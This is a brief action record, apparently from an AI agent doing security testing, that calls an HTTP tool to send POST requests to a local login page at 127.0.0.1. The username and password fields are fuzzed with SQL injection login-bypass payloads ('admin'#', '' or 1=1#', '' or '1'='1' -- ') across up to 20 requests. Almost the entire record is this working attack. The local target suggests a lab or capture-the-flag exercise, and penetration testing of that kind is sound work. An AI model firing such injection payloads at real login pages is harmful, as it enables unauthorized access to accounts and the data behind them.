# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"password":"{{params(p)}}","username":"{{params(u)}}"},"fuzztag":true,"keyword":"not the admin","max-requests":20,"method":"POST","url":"http://127.0.0.1:32812/index.php","variables":{"p":["x","' or '1'='1","') or ('1'='1","' or '1'='1' -- "],"u":["admin","admin'#","admin' or '1'='1","' or 1=1#"]}},"identifier":"sqli_variants_batch2"}
```

